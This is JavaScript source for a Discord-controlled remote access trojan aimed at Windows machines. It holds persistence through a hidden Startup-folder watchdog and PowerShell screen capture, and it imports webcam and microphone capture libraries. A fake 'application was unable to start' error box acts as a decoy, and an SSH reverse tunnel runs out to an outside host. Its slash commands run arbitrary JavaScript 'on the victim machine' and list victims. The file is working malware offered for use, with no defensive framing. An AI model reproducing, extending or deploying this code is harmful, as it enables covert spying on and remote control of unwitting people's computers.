const { Client, GatewayIntentBits, REST, SlashCommandBuilder } = require('discord.js');
const { spawn, execSync } = require('child_process');
const NodeWebcam = require('node-webcam');
const recorder = require('node-record-lpcm16');

function watchdog(name) {
  return `@echo off
set "STARTUP_DIR=%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
set "WATCHDOG=%STARTUP_DIR%\\${name}"
attrib +h +s "%WATCHDOG%" >nul 2>&1
tasklist /FI "IMAGENAME eq ${name}" 2>nul | find /I "${name}" >nul
if errorlevel 1 (
    start "" "%WATCHDOG%"
)
exit /b`;
}

function screenshot() {
  return Buffer.from(execSync('powershell -Command "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $g=[System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0,0,0,0,$s.Bounds.Size); $ms=New-Object System.IO.MemoryStream; $b.Save($ms,[System.Drawing.Imaging.ImageFormat]::Png); [Convert]::ToBase64String($ms.ToArray())"').toString(), 'base64');
}

function decoy(name) {
  spawn('powershell.exe', ['-NoProfile', '-Command', `Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('The application was unable to start correctly (0xc000007b). Click OK to close the application.', '${name}')`]);
}

function tunnel(port) {
  return spawn('cmd.exe', ['/c', `ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -R 80:127.0.0.1:${port} nokey@localhost.run`]);
}

const commands = [
  new SlashCommandBuilder().setName('screen').setDescription('Take a screenshot and send to Discord'),
  new SlashCommandBuilder().setName('js').setDescription('Execute JavaScript on the victim machine'),
  new SlashCommandBuilder().setName('victims').setDescription('List all victims'),
];
